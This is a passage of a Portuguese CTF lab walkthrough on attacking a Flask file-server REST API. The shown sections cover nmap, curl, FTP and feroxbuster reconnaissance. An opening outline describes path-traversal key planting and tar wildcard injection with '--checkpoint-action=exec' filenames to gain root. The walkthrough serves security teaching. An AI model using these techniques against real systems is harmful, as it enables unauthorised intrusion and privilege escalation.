---
tags: [ctf, offsec, rest-api, path-traversal, file-upload, tar-wildcard, bash-gobbling, privesc]
alvo: 192.168.147.249
servico: "Python File Server REST API v2.5 (Flask/Werkzeug) + SSH + Apache (decoy) + FTP (decoy)"
cve: "N/A - vulnerabilidade de lógica de aplicação (path traversal) + má configuração de cron (tar wildcard)"
nivel: iniciante-intermediario
status: root obtido
data: 2026-07-27
atacante_ip: 192.168.45.154 (tun0)
---

# Walkthrough Didático — Python File Server REST API + Tar Wildcard Privesc (192.168.147.249)

> **Para quem é este documento:** escrito para alguém que **nunca** explorou uma API REST customizada nem ouviu falar em "tar wildcard injection". Cada comando vem com a pergunta que ele responde, os parâmetros explicados um por um, a saída real obtida nesta sessão, e o raciocínio que levou ao próximo passo. Nada aqui foi fabricado — todo bloco de saída é copiado literalmente do terminal desta exploração.
>
> 📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`shell.sh`, `id_ed25519_alfredo.pub`).

## Índice

1. [Pré-requisitos](#pré-requisitos)
2. [Como pensar — mapa mental da cadeia completa](#como-pensar--mapa-mental-da-cadeia-completa)
3. [Fase 1 — Verificar a VPN e descobrir o alvo](#fase-1--verificar-a-vpn-e-descobrir-o-alvo)
4. [Fase 2 — Varredura de portas (nmap em duas etapas)](#fase-2--varredura-de-portas-nmap-em-duas-etapas)
5. [Fase 3 — Enumeração web manual (headers, fingerprint, arquivos sensíveis)](#fase-3--enumeração-web-manual-headers-fingerprint-arquivos-sensíveis)
6. [Fase 4 — Descobrindo a API REST escondida (feroxbuster)](#fase-4--descobrindo-a-api-rest-escondida-feroxbuster)
7. [Fase 5 — Conversando com a API: /info, /help, /file-list](#fase-5--conversando-com-a-api-info-help-file-list)
8. [Fase 6 — Explorando o upload: path traversal + bypass de extensão](#fase-6--explorando-o-upload-path-traversal--bypass-de-extensão)
9. [Fase 7 — Acesso inicial via SSH e flag de usuário](#fase-7--acesso-inicial-via-ssh-e-flag-de-usuário)
10. [Fase 8 — Enumeração pós-exploração (sudo, cron, SUID)](#fase-8--enumeração-pós-exploração-sudo-cron-suid)
11. [Fase 9 — Escalação de privilégios: Tar Wildcard Injection / Bash Gobbling](#fase-9--escalação-de-privilégios-tar-wildcard-injection--bash-gobbling)
12. [Fase 10 — Root confirmado e flag final](#fase-10--root-confirmado-e-flag-final)
13. [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
14. [Causa-raiz e correção de cada vulnerabilidade](#causa-raiz-e-correção-de-cada-vulnerabilidade)
15. [Glossário](#glossário)
16. [Checklist final — o que sempre observar](#checklist-final--o-que-sempre-observar)
17. [Auditoria do documento](#auditoria-do-documento)

---

## Pré-requisitos

Ferramentas usadas nesta exploração, todas já presentes por padrão no Kali Linux:

| Ferramenta | Versão testada | Objetivo geral | Instalação (se faltar) |
|---|---|---|---|
| `nmap` | 7.99 | Varredura de portas e detecção de serviço/versão | `sudo apt-get install -y nmap` |
| `curl` | qualquer recente | Fazer requisições HTTP manuais (headers, GET, POST multipart) | já vem no Kali |
| `whatweb` | qualquer recente | Fingerprint de tecnologia web por assinatura | `sudo apt-get install -y whatweb` |
| `feroxbuster` | 2.13.1 | Força bruta de diretórios/arquivos web | `sudo apt-get install -y feroxbuster` |
| `ssh` / `ssh-keygen` | OpenSSH cliente | Gerar par de chaves e conectar por SSH | já vem no Kali |
| `ftp` | cliente padrão | Testar login FTP anônimo | já vem no Kali |

**Valores desta sessão (ajuste para o seu ambiente):**

| Valor | Nesta sessão | Como obter no seu ambiente |
|---|---|---|
| IP do alvo | `192.168.147.249` | Fornecido pelo enunciado do laboratório |
| IP do atacante (interface VPN) | `192.168.45.154` (interface `tun0`) | `ip addr show tun0 \| grep "inet "` |

> ⚠️ Todos os IPs e portas abaixo são os valores **reais** obtidos durante esta exploração — não são placeholders. Se você estiver reproduzindo em outra instância do laboratório, o IP do alvo provavelmente será diferente; refaça a Fase 2 para obter o seu.

> 📁 **Pasta de trabalho local:** todos os arquivos gerados no atacante (chaves SSH, arquivos de teste) foram salvos em `/tmp/pentest-40/` nesta sessão. Use qualquer pasta de sua preferência no seu Kali — só ajuste o caminho nos comandos abaixo de acordo. Crie-a antes de começar com `mkdir -p /tmp/pentest-40`.

---

## Como pensar — mapa mental da cadeia completa

Antes de entrar em comandos, vale fixar o mapa mental de **por que** cada fase leva à próxima. Esta máquina tem duas cadeias de raciocínio distintas, encadeadas:

```
[1] Portas abertas (nmap)
      │
      ├─ 21 FTP  ──────────────► login anônimo funciona, mas dados travam (decoy/ruído)
      ├─ 40080 Apache ─────────► página de teste genérica (decoy/ruído)
      ├─ 25022 SSH  ───────────► inútil sem credencial... por enquanto
      └─ 33414 Flask/Werkzeug ─► ALVO REAL: API REST customizada
                                       │
                                       ▼
[2] Fingerprint por força bruta (feroxbuster) revela /info e /help
                                       │
                                       ▼
[3] /help lista os comandos da API: file-list (ler diretórios) e file-upload (gravar arquivo)
                                       │
                                       ▼
[4] file-list vira um "cat -R" remoto sem autenticação → mapeamos o disco do alvo
      (achamos /home/alfredo/.ssh/id_rsa e id_rsa.pub, mas SEM authorized_keys)
                                       │
                                       ▼
[5] file-upload aceita um campo "filename" que NÃO É VALIDADO contra path traversal
      → gravamos nosso ../home/alfredo/.ssh/authorized_keys
      → mas a extensão é checada... só que a checagem valida o arquivo ERRADO
      → bypass: nomeamos o arquivo local como .txt, mas o destino real é outro
                                       │
                                       ▼
[6] SSH como alfredo, sem senha, só com a chave privada correspondente
      → flag de usuário em /home/alfredo/local.txt
                                       │
                                       ▼
[7] Dentro da máquina: sudo -l pede senha (sem sorte), mas /etc/crontab
      revela um script rodando como ROOT a cada minuto
                                       │
                                       ▼
[8] O script root faz "tar czf arquivo.tar.gz *" dentro de uma pasta
      QUE ALFREDO PODE ESCREVER → clássico "tar wildcard injection"
      (também chamado de "Bash Gobbling" quando os nomes de arquivo
      são engolidos pelo shell/tar como se fossem opções de linha de comando)
                                       │
                                       ▼
[9] Criamos arquivos com nome "--checkpoint=1" e "--checkpoint-action=exec=sh shell.sh"
      → quando o "*" expande, o tar LÊ esses nomes como flags, não como arquivos
      → tar executa shell.sh COMO ROOT
                                       │
                                       ▼
[10] shell.sh grava nossa chave pública em /root/.ssh/authorized_keys
      → SSH como root → flag final em /root/proof.txt
```

A ideia central que percorre a máquina inteira: **"o que este processo tem permissão de fazer, e quem controla os dados que ele processa?"** A API roda como o usuário `alfredo` e escreve onde mandamos (controlamos o dado). O cron roda como `root` e processa nomes de arquivo dentro de uma pasta que `alfredo` controla (controlamos o dado de novo, só que agora o "processo" é o `tar`, e o "dado" processado vira comando).

---

## Fase 1 — Verificar a VPN e descobrir o alvo

**Objetivo:** antes de escanear qualquer coisa, confirmar que o túnel VPN do laboratório está de pé e qual é o meu próprio IP dentro dele — sem isso, qualquer scan simplesmente não chega ao alvo (timeout silencioso, fácil de confundir com "host down").

```bash
ip addr show tun0 | grep "inet "
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip addr show tun0` | Mostra os detalhes de configuração de rede da interface `tun0` (a interface virtual criada pelo cliente OpenVPN/WireGuard do laboratório) | `tun0` é, por convenção nos labs OffSec/HTB/TryHackMe, o nome da interface de VPN — é por ela que o tráfego chega até a rede isolada do laboratório |
| `\|` (pipe) | Pega a saída do comando à esquerda e a entrega como entrada do comando à direita | Sem o pipe, teríamos que ler manualmente um bloco grande de texto só para achar uma linha |
| `grep "inet "` | Filtra apenas as linhas que contêm o texto literal `inet ` (com espaço depois, para não pegar `inet6`) | Queremos só a linha do endereço IPv4 atribuído à interface, ignorando o resto da configuração (MAC, flags, MTU) |

**Saída obtida:**

```
    inet 192.168.45.154/24 brd 192.168.45.255 scope global tun0
```

**O que observar:** a presença da linha confirma que a interface existe e tem um IP válido (`192.168.45.154`). Se o comando não retornasse nada, o próximo passo seria reconectar a VPN — nunca prosseguir para o nmap sem essa confirmação, porque um scan contra uma VPN caída não retorna erro claro, apenas portas "filtered" ou timeout total, o que pode ser mal interpretado como "firewall do alvo".

**Por quê:** todo IP que aparecer mais adiante nos comandos (por exemplo, quando formos configurar um listener de reverse shell) precisa vir desta interface `tun0`, nunca da interface Wi-Fi/Ethernet local da sua máquina Kali — só o tráfego por `tun0` chega até a rede do laboratório.

---

## Fase 2 — Varredura de portas (nmap em duas etapas)

### Etapa 1 — Descoberta rápida de todas as portas abertas

**Objetivo:** o `nmap` é a ferramenta padrão de descoberta de portas/serviços; rodamos primeiro uma varredura ampla e rápida (todas as 65535 portas TCP) só para saber ONDE olhar, sem gastar tempo identificando versões ainda.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.147.249
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | Varre **todas** as 65535 portas TCP (equivalente a `-p1-65535`) | Muitos laboratórios escondem o serviço vulnerável em portas altas incomuns (como veremos: 25022, 33414, 40080) — limitar às "top 1000" portas do nmap perderia o alvo real |
| `--open` | Mostra na saída apenas portas com estado `open`, omitindo `closed`/`filtered` | Reduz ruído visual — não precisamos ver as ~65000 portas fechadas |
| `-T5` | Define o "timing template" mais agressivo do nmap (0=paranoico/lento até 5=insano/rápido) | Em laboratórios controlados (não redes de produção de terceiros) não há risco de IDS/rate-limit real nos preocupando, então priorizamos velocidade |
| `--min-rate=5000` | Força o nmap a enviar no mínimo 5000 pacotes por segundo | Junto com `-T5`, garante que o scan de 65535 portas termine em segundos, não minutos |
| `-Pn` | Pula a etapa de "host discovery" (ping ICMP) e assume que o host está ativo | Muitos alvos de CTF bloqueiam ICMP (ping); sem `-Pn` o nmap poderia concluir erroneamente "host down" e nem tentar escanear as portas |
| `-n` | Desativa resolução de DNS reverso para o IP | Não há DNS relevante num IP interno de laboratório; pular essa etapa economiza tempo |
| `192.168.147.249` | IP do alvo, fornecido pelo enunciado do laboratório | — |

**Saída obtida:**

```
Nmap scan report for 192.168.147.249
Host is up (0.15s latency).
Not shown: 65524 filtered tcp ports (no-response), 7 closed tcp ports (reset)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE
21/tcp    open  ftp
25022/tcp open  unknown
33414/tcp open  unknown
40080/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 26.54 seconds
```

**O que observar:** quatro portas abertas, e três delas (`25022`, `33414`, `40080`) aparecem como `unknown` — o nmap não conseguiu identificar o serviço sem uma varredura mais profunda. Isso é normal nesta etapa 1: aqui só queremos a **lista de portas**, não os detalhes.

> **P1 do guia mestre deste vault:** anotar as portas reais (`21,25022,33414,40080`) para digitar diretamente no `-p` da etapa 2 — nunca usar uma variável de shell tipo `$ports` no comando real, por legibilidade e reprodutibilidade.

**Decisão tomada com base nisso:** prosseguir para a etapa 2 do nmap especificando exatamente essas 4 portas, agora com detecção de versão e scripts padrão, para descobrir o que de fato está rodando em cada uma.

### Etapa 2 — Detalhamento de versão e scripts NSE nas portas encontradas

**Objetivo:** identificar a versão exata de cada serviço (o dado que leva a CVEs conhecidos) e rodar os scripts de enumeração padrão do nmap (`-sC`), que já trazem informações extras como banners e configurações.

```bash
nmap -p21,25022,33414,40080 -sC -sV -oN /tmp/nmap_192.168.147.249.txt 192.168.147.249
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p21,25022,33414,40080` | Restringe o scan apenas às portas já confirmadas abertas na etapa 1 (valores reais, copiados da saída anterior) | Rodar `-sC -sV` (que são mais lentos, pois interagem com cada serviço) em todas as 65535 portas seria um desperdício de tempo — já sabemos onde olhar |
| `-sC` | Executa o conjunto padrão de scripts NSE (Nmap Scripting Engine) contra cada porta aberta | Esses scripts trazem informações extras automaticamente: banners, listagem de diretório FTP anônimo, chaves de host SSH, títulos de página HTTP, métodos HTTP permitidos, etc. |
| `-sV` | Tenta identificar a versão exata do software rodando em cada porta (não só o protocolo) | A versão exata é o dado que buscamos depois no SearchSploit/CVE — "vsftpd" sozinho não é suficiente, precisamos de "vsftpd 3.0.3" |
| `-oN /tmp/nmap_192.168.147.249.txt` | Salva a saída em formato "normal" (texto legível) no caminho indicado | Convenção do laboratório: guardar outputs em `/tmp/` para referência posterior sem precisar rodar o scan de novo |
| `192.168.147.249` | IP do alvo | — |

**Saída obtida:**

```
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 192.168.45.154
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
25022/tcp open  ssh     OpenSSH 8.6 (protocol 2.0)
| ssh-hostkey: 
|   256 68:c6:05:e8:dc:f2:9a:2a:78:9b:ee:a1:ae:f6:38:1a (ECDSA)
|_  256 e9:89:cc:c2:17:14:f3:bc:62:21:06:4a:5e:71:80:ce (ED25519)
33414/tcp open  http    Werkzeug httpd 2.2.3 (Python 3.9.13)
|_http-title: 404 Not Found
|_http-server-header: Werkzeug/2.2.3 Python/3.9.13
40080/tcp open  http    Apache httpd 2.4.53 ((Fedora))
|_http-server-header: Apache/2.4.53 (Fedora)
|_http-title: My test page
| http-methods: 
|_  Potentially risky methods: TRACE
Service Info: OS: Unix
```

**O que observar (raciocínio porta a porta):**

- **Porta 21 (FTP):** o script `ftp-anon` do NSE já testou login anônimo automaticamente e confirmou `Anonymous FTP login allowed`. Isso é uma pista de baixo custo — vale testar, mas repare também na linha `Can't get directory listing: TIMEOUT`, um sinal antecipado de que a listagem/transferência de dados pode não funcionar (veremos isso confirmado na Fase 3).
- **Porta 25022 (SSH):** versão `OpenSSH 8.6`, recente — sem CVE de autenticação óbvio. A porta em si é o destino final que queremos alcançar com uma credencial, não um vetor de exploração direto.
- **Porta 33414 (HTTP):** o cabeçalho `Server: Werkzeug/2.2.3 Python/3.9.13` é a pista mais importante deste scan. Werkzeug é o servidor de desenvolvimento embutido do framework **Flask** (Python) — ou seja, isto não é um site estático, é uma aplicação Python rodando em modo de desenvolvimento, frequentemente usada para expor APIs customizadas em laboratórios. O título `404 Not Found` na raiz (`/`) é normal em Flask: significa apenas que não existe uma rota cadastrada para `/`, não que o serviço esteja quebrado.
- **Porta 40080 (HTTP):** Apache/Fedora com um título genérico "My test page" — visualmente parece um site de teste comum (veremos na Fase 3 que é, de fato, uma página decoy sem relevância para a exploração).

**Decisão tomada com base nisso:** como a porta 33414 é a única que sugere uma aplicação Python customizada (potencial API), ela se torna o foco principal da Fase 3 em diante. FTP (21) e Apache (40080) serão verificados rapidamente por completude, mas sem expectativa alta.

---

## Fase 3 — Enumeração web manual (headers, fingerprint, arquivos sensíveis)

Antes de qualquer scan agressivo de diretórios, o guia mestre deste vault manda checar rapidamente cabeçalhos HTTP, fingerprint de tecnologia e arquivos sensíveis padrão — são checagens de custo baixíssimo (segundos) e retorno potencialmente alto.

### 3.1 — Cabeçalhos HTTP das duas portas web

**Objetivo:** o cabeçalho `Server:` de uma resposta HTTP costuma revelar a tecnologia exata por trás do serviço, às vezes até a versão — sem precisar de nenhuma ferramenta além do `curl`.

```bash
curl -sI http://192.168.147.249:33414/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | Modo silencioso — não mostra barra de progresso do curl | Deixa a saída limpa, só com o que nos interessa |
| `-I` | Faz uma requisição `HEAD` em vez de `GET` (só cabeçalhos, sem corpo) | Mais rápido — não precisamos do HTML/JSON completo só para ver os cabeçalhos |
| `http://192.168.147.249:33414/` | URL do alvo, porta identificada na Fase 2 | — |

**Saída obtida:**

```
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/2.2.3 Python/3.9.13
Date: Tue, 28 Jul 2026 00:28:08 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 207
Connection: close
```

```bash
curl -sI http://192.168.147.249:40080/
```

**Saída obtida:**

```
HTTP/1.1 200 OK
Date: Tue, 28 Jul 2026 00:28:09 GMT
Server: Apache/2.4.53 (Fedora)
Last-Modified: Tue, 28 Mar 2023 07:19:03 GMT
ETag: "444-5f7f0ac9afaad"
Accept-Ranges: bytes
Content-Length: 1092
Content-Type: text/html; charset=UTF-8
```

**O que observar:** a porta 40080 retorna `200 OK` com um `Last-Modified` de 2023 — um arquivo estático antigo, sem sinal de aplicação dinâmica. A porta 33414 confirma novamente Werkzeug/Flask.

### 3.2 — Conteúdo da página Apache (40080)

**Objetivo:** ver com os próprios olhos o que a porta 40080 serve, em vez de confiar só no cabeçalho — pode haver comentários HTML, links para outros caminhos, ou pistas de virtual host.

```bash
curl -s http://192.168.147.249:40080/
```

**Saída obtida (conteúdo integral):**

```html
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="utf-8">
    <title>My test page</title>
    <link href="http://fonts.googleapis.com/css?family=Open+Sans" rel="stylesheet" type="text/css">
    <link href="styles/style.css" rel="stylesheet" type="text/css">
  </head>
  <body>
    <h1>Mozilla is cool</h1>
    <img src="images/firefox-icon.png" alt="The Firefox logo: a flaming fox surrounding the Earth.">
    <p>At Mozilla, we're a global community of</p>
    <ul>
      <li>technologists</li>
      <li>thinkers</li>
      <li>builders</li>
    </ul>
    <p>working together to keep the Internet alive and accessible, so people worldwide can be informed contributors and creators of the Web. We believe this act of human collaboration across an open platform is essential to individual growth and our collective future.</p>
    <p>Read the <a href="https://www.mozilla.org/en-US/about/manifesto/">Mozilla Manifesto</a> to learn even more about the values and principles that guide the pursuit of our mission.</p>
  </body>
</html>
```

**O que observar:** este é literalmente o tutorial de exemplo padrão da Mozilla ("Your first website" / MDN), reconhecível pelo texto "Mozilla is cool" e o link para o Manifesto Mozilla. Não há nada customizado, nenhum comentário oculto, nenhuma rota escondida.

**Decisão tomada com base nisso:** a porta 40080 é um **decoy** (isca) — conteúdo genérico de tutorial, sem relação com a exploração. Não vale investir mais tempo em força bruta de diretórios nela. Todo o foco continua na porta 33414.

### 3.3 — Fingerprint com whatweb

**Objetivo:** confirmar a análise manual com uma ferramenta especializada em fingerprint de tecnologia web. O `whatweb` mantém um banco de assinaturas (padrões de HTML, headers, cookies, favicon hash) e reconhece frameworks/CMS que o `curl -sI` sozinho não detectaria em casos menos óbvios que este.

```bash
whatweb http://192.168.147.249:33414/
```

**Saída obtida:**

```
http://192.168.147.249:33414/ [404 Not Found] Country[RESERVED][ZZ], HTML5, HTTPServer[Werkzeug/2.2.3 Python/3.9.13], IP[192.168.147.249], Python[3.9.13], Title[404 Not Found], Werkzeug[2.2.3]
```

```bash
whatweb http://192.168.147.249:40080/
```

**Saída obtida:**

```
http://192.168.147.249:40080/ [200 OK] Apache[2.4.53], Country[RESERVED][ZZ], HTML5, HTTPServer[Fedora Linux][Apache/2.4.53 (Fedora)], Title[My test page], Title[My test page][2m[33m], IP[192.168.147.249], Country[RESERVED][ZZ], HTML5, HTTPServer[Fedora Linux][Apache/2.4.53 (Fedora)], Title[My test page]
```

**O que observar:** o `whatweb` não encontrou nenhuma assinatura de CMS conhecido (WordPress, Joomla, Drupal etc.) em nenhuma das duas portas — reforça a conclusão de que a porta 33414 é uma aplicação **customizada** (não um produto de prateleira com CVE catalogado), o que muda a estratégia: em vez de buscar CVE por nome de CMS, vamos ter que **enumerar os endpoints manualmente**.

### 3.4 — Arquivos sensíveis padrão

**Objetivo:** antes de qualquer força bruta pesada, testar rapidamente uma lista curta de arquivos que costumam vazar informação em aplicações web mal configuradas (chave `.env`, repositório `.git` exposto, arquivos de configuração etc.).

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php config.php backup.zip .htaccess; do CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.147.249:40080/$f); [ "$CODE" != "404" ] && echo "$CODE -> /$f"; done
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `for f in ...; do ... done` | Laço de shell: repete o comando interno para cada nome de arquivo da lista | Testar vários arquivos de uma vez, sem repetir o comando manualmente |
| `curl -so /dev/null` | Faz a requisição e descarta o corpo da resposta (`-o /dev/null`), mantendo o modo silencioso (`-s`) | Não nos importa o conteúdo aqui, só o código de status HTTP |
| `-w "%{http_code}"` | Instrui o curl a imprimir apenas o código de status HTTP da resposta, no formato indicado | É o único dado que queremos capturar desta requisição |
| `CODE=$(...)` | Substituição de comando: executa o `curl` entre parênteses e guarda o resultado (o código HTTP) na variável `CODE` | Precisamos comparar esse valor na condição seguinte |
| `[ "$CODE" != "404" ]` | Teste condicional do shell: verdadeiro se o código **não** for 404 (arquivo inexistente) | Só queremos ver na tela os arquivos que existem (200) ou estão proibidos (403) — 404 é ruído |
| `&&` | Executa o comando à direita **somente se** o teste à esquerda for verdadeiro | Encadeamento condicional: só faz `echo` quando o arquivo realmente respondeu algo diferente de 404 |
| `echo "$CODE -> /$f"` | Imprime o código encontrado e o nome do arquivo testado | Formato de saída legível |

**Saída obtida:**

```
403 -> /.htaccess
```

**O que observar:** apenas `.htaccess` retornou algo diferente de 404, e foi um `403 Forbidden` — comportamento padrão do Apache (o arquivo existe fisicamente, mas o próprio Apache bloqueia acesso a ele por segurança, já que é um arquivo de configuração interno). Isso não é uma vulnerabilidade, é o Apache funcionando como esperado.

**Decisão tomada com base nisso:** nenhum arquivo sensível vazado na porta 40080. Sem indícios ali, o foco permanece 100% na porta 33414.

### 3.5 — FTP anônimo (porta 21)

**Objetivo:** o NSE já confirmou `Anonymous FTP login allowed` na Fase 2 — vamos confirmar manualmente e tentar listar o diretório.

🖥️ **Na interface (jeito simples):** abrir o gerenciador de arquivos do Kali (ou o Firefox) e digitar na barra de endereço `ftp://anonymous:anonymous@192.168.147.249/` — a maioria dos gerenciadores de arquivo GNOME/Nautilus consegue navegar em FTP diretamente.

🤖 **Como eu fiz (headless/script):**

```bash
ftp -inv 192.168.147.249 <<'EOF'
user anonymous anonymous
ls -la
EOF
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ftp` | Cliente FTP de linha de comando | Ferramenta padrão para testar o serviço identificado na porta 21 |
| `-i` | Desativa o modo interativo de confirmação para múltiplas transferências (prompt) | Evita que o cliente pergunte "yes/no" durante o script |
| `-n` | Não tenta fazer login automático usando `.netrc` | Queremos controlar manualmente o login (`user anonymous anonymous`) |
| `-v` | Modo verboso — mostra as respostas do servidor na tela | Precisamos ver os códigos de resposta do protocolo FTP para diagnosticar |
| `<<'EOF' ... EOF` | "Here-document": envia todo o texto entre as duas marcações `EOF` como se fosse digitado interativamente no `ftp` | Forma de automatizar uma sessão de FTP sem precisar digitar comando por comando manualmente |
| `user anonymous anonymous` | Comando FTP que faz login com usuário `anonymous` e senha `anonymous` (convenção de FTP anônimo) | Testar exatamente o que o NSE já indicou como permitido |
| `ls -la` | Comando FTP para listar o diretório atual, com detalhes | Ver o conteúdo disponibilizado publicamente |

**Saída obtida:**

```
Connected to 192.168.147.249.
220 (vsFTPd 3.0.3)
331 Please specify the password.
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
229 Entering Extended Passive Mode (|||33692|)
ftp: Can't connect to `192.168.147.249:33692': Connection timed out
200 EPRT command successful. Consider using EPSV.
```

**O que observar:** o login (`230 Login successful`) funcionou perfeitamente, confirmando o que o NSE já indicara. Porém, a listagem trava: em **modo passivo** (`229 Entering Extended Passive Mode`), o servidor abre uma porta de dados aleatória (`33692` nesta tentativa) e espera que o cliente se conecte nela — mas essa porta **não estava na lista de portas abertas** encontrada na Fase 2 (só 21, 25022, 33414, 40080), ou seja, o firewall do laboratório bloqueia essa conexão de dados de saída, gerando o erro `Connection timed out`. O cliente então tentou automaticamente o **modo ativo** (`EPRT`), mas o resultado seria o mesmo problema em sentido inverso (o servidor tentaria conectar de volta numa porta do nosso lado que também não está liberada).

**Decisão tomada com base nisso:** o FTP permite login mas não permite transferência de dados/listagem — na prática é um vetor **inutilizável** neste laboratório (provavelmente um decoy de reconhecimento, já que os objetivos do laboratório mencionam explicitamente API REST + upload de arquivo + cron, não FTP). Descartamos a porta 21 e seguimos 100% para a porta 33414.

---

## Fase 4 — Descobrindo a API REST escondida (feroxbuster)

**Hipótese:** a porta 33414 é Flask/Werkzeug, mas a raiz (`/`) retorna 404. Isso quer dizer que existem rotas cadastradas na aplicação que não são a raiz — precisamos descobrir os *nomes* dessas rotas. Como não há CMS conhecido (fase 3.3 já descartou isso) e não há JavaScript/HTML para ler (a raiz é um 404 puro, sem corpo útil), a única forma de descobrir rotas escondidas é por força bruta de nomes comuns.

> Segundo a tabela de decisão do guia mestre deste vault: "Tecnologia identificada mas sem CMS → Ferox com extensões relevantes para a stack". Exatamente o nosso caso: sabemos que é Python/Flask, mas não há CMS — então vamos direto ao feroxbuster em vez de perder tempo tentando adivinhar manualmente.

**Objetivo do feroxbuster:** é um "brute forcer" de conteúdo web — ele pega uma lista de palavras (wordlist) e testa cada uma como se fosse um caminho da URL (`/palavra`), reportando quais delas retornam um código de resposta "interessante" (não 404). É a ferramenta certa aqui porque a aplicação não tem nenhuma pista textual (sem HTML, sem JS, sem comentários) — a única forma de achar rotas é tentando nomes.

```bash
feroxbuster -u http://192.168.147.249:33414 -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt -x php,json,txt -t 100 --depth 2 -C 404,403 -o /tmp/ferox_33414.txt -q
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-u http://192.168.147.249:33414` | Define a URL base a partir da qual cada palavra da wordlist será testada | Porta identificada como a aplicação Flask alvo |
| `-w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt` | Caminho da wordlist a usar — o SecLists é um pacote padrão do Kali com milhares de wordlists de segurança já categorizadas | `raft-large-words.txt` é uma wordlist genérica e ampla, boa escolha quando não sabemos a tecnologia exata por trás (framework Python genérico, sem convenção de nomes de rota conhecida) |
| `-x php,json,txt` | Além de testar cada palavra "pura", também testa cada palavra com essas extensões coladas (ex: `palavra.json`) | Como é uma API, é comum que respostas venham em JSON; `.txt` e `.php` cobrem outras convenções comuns de arquivo |
| `-t 100` | Define 100 threads simultâneas (requisições em paralelo) | Acelera o scan; em um laboratório controlado não há preocupação com detecção/rate-limit |
| `--depth 2` | Limita a profundidade de recursão a 2 níveis (ex: `/pasta/subpasta`, mas não `/pasta/sub/sub2/sub3`) | Evita que o scan vá recursivamente para sempre caso encontre diretórios que levem a mais diretórios |
| `-C 404,403` | Filtra ("Content filter") da saída as respostas com esses códigos de status | Queremos ver só o que **não** é 404 (não encontrado) nem 403 (proibido) — ou seja, o que existe e é acessível |
| `-o /tmp/ferox_33414.txt` | Salva toda a saída (incluindo metadados de configuração) no arquivo indicado | Registro para conferência posterior, seguindo a convenção do laboratório de salvar tudo em `/tmp/` |
| `-q` | Modo "quiet" — suprime o banner inicial decorativo do feroxbuster | Deixa a saída mais limpa |

**Saída obtida (filtrada — a saída bruta também contém metadados de configuração em formato de log, que foram omitidos aqui por não serem relevantes ao resultado):**

```
200      GET        1l       14w       98c http://192.168.147.249:33414/info
200      GET        1l       19w      137c http://192.168.147.249:33414/help
```

> (saída truncada — a real contém também linhas de configuração/metadados do próprio feroxbuster no arquivo `/tmp/ferox_33414.txt`, que não são resultados de rota e foram omitidas aqui por não agregarem à exploração)

**O que observar:** de milhares de palavras testadas, apenas duas rotas responderam com `200 OK`: `/info` e `/help`. Ambas têm nomes que sugerem uma API "auto-documentada" (comum em ferramentas simples/didáticas) — o nome `/help` em particular é a pista mais forte: APIs REST simples costumam ter uma rota `/help` que lista os próprios comandos disponíveis, como uma espécie de manual embutido.

**Decisão tomada com base nisso:** interromper o feroxbuster (já obtivemos o que precisávamos) e investigar manualmente o conteúdo de `/info` e principalmente `/help`, que provavelmente vai nos dar o "mapa" completo da API sem precisar continuar forçando bruta.

```bash
pkill -f "feroxbuster.*33414"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `pkill` | Encerra processos pelo nome/padrão, em vez de precisar descobrir o PID manualmente | Rápido para interromper o scan em segundo plano assim que temos o que precisamos |
| `-f "feroxbuster.*33414"` | Casa o padrão contra a **linha de comando completa** do processo (não só o nome do executável), usando expressão regular | Garante que matamos especificamente o feroxbuster desta sessão (contra a porta 33414), sem afetar outros processos com nome parecido |

---

## Fase 5 — Conversando com a API: /info, /help, /file-list

### 5.1 — /info e /help

**Objetivo:** ler o conteúdo das duas rotas encontradas para entender o que a API faz e quais outras rotas existem.

```bash
curl -s http://192.168.147.249:33414/info
```

**Saída obtida:**

```json
["Python File Server REST API v2.5","Author: Alfredo Moroder","GET /help = List of the commands"]
```

```bash
curl -s http://192.168.147.249:33414/help
```

**Saída obtida:**

```json
["GET /info : General Info","GET /help : This listing","GET /file-list?dir=/tmp : List of the files","POST /file-upload : Upload files"]
```

**O que observar:** duas informações valiosíssimas nesta única resposta:

1. **O nome do autor, "Alfredo Moroder"** — em máquinas de laboratório, o nome do desenvolvedor da aplicação costuma coincidir com o nome do usuário do sistema operacional que a executa. Isso é uma **hipótese a confirmar**, não um fato ainda — vamos verificar mais adiante se existe um usuário `alfredo` no sistema.
2. **O mapa completo da API:** existem exatamente 4 rotas, e as duas que ainda não conhecíamos são `GET /file-list?dir=` (lista arquivos de um diretório) e `POST /file-upload` (envia um arquivo). A rota de listagem já vem com um exemplo de uso na própria documentação (`?dir=/tmp`), então não precisamos adivinhar o nome do parâmetro.

**Decisão tomada com base nisso:** já que a documentação da própria API entrega o parâmetro exato (`dir`), vamos usá-lo imediatamente para navegar pelo sistema de arquivos do alvo **sem nenhuma autenticação** — um sinal claro de vulnerabilidade de design (a API não distingue "listar minha pasta de trabalho" de "listar qualquer pasta do sistema").

